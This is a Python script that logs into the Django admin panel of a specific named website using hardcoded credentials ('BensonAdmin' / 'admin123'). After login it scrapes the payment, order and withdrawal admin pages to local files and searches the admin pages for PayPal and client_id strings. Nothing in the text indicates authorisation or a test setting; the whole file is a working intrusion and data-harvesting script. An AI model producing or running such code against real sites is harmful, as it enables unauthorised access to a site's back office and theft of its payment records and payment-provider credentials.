import urllib.request,urllib.cookiejar,urllib.parse,re,sys
BASE="https://sharp-student-docs.onrender.com"
cj=urllib.cookiejar.CookieJar()
op=urllib.request.build_opener(urllib.request.HTTPCookieProcessor(cj))
UA='Mozilla/5.0'
def get(u):
    r=urllib.request.Request(u,headers={'User-Agent':UA}); x=op.open(r,timeout=40); return x.status,x.read()
def post(u,d):
    b=urllib.parse.urlencode(d).encode(); r=urllib.request.Request(u,data=b,headers={'User-Agent':UA,'Referer':u,'Content-Type':'application/x-www-form-urlencoded'})
    try:
        x=op.open(r,timeout=40); return x.status,x.read(),x.geturl()
    except urllib.error.HTTPError as e: return e.code,e.read(),u
try:
    s,b=get(BASE+"/admin/login/")
except Exception as e:
    print('BASEERR',repr(e)[:120]); sys.exit()
print('LOGINPAGE',s,len(b))
m=re.search(rb'name="csrfmiddlewaretoken" value="([^"]+)"',b)
tok=m.group(1).decode() if m else ''
print('TOK',bool(tok))
s,b,u=post(BASE+"/admin/login/?next=/admin/",{'csrfmiddlewaretoken':tok,'username':'BensonAdmin','password':'admin123','next':'/admin/'})
print('POST',s,u,len(b))
open('admin_home.html','wb').write(b)
print('ADMINHOME', b'BensonAdmin' in b or b'Django administration' in b)
if b'Django administration' in b or b'BensonAdmin' in b:
    for path in ['/admin/','/admin/payments/payment/','/admin/documents/order/','/admin/withdrawal_admin/'.replace('_admin','')]:
        try:
            s2,b2=get(BASE+path); print('PAGE',path,s2,len(b2))
            open('adm_'+re.sub(r'\W','_',path)+'.html','wb').write(b2)
        except Exception as e: print('PAGEERR',path,repr(e)[:80])
    # look for app settings / paypal
    for path in ['/admin/','/admin/documents/','/admin/sales/']:
        try:
            s3,b3=get(BASE+path); 
            for kw in [b'paypal',b'PayPal',b'client_id',b'Client ID']:
                if kw in b3: print('HIT',path,kw)
        except: pass
print('DONE')
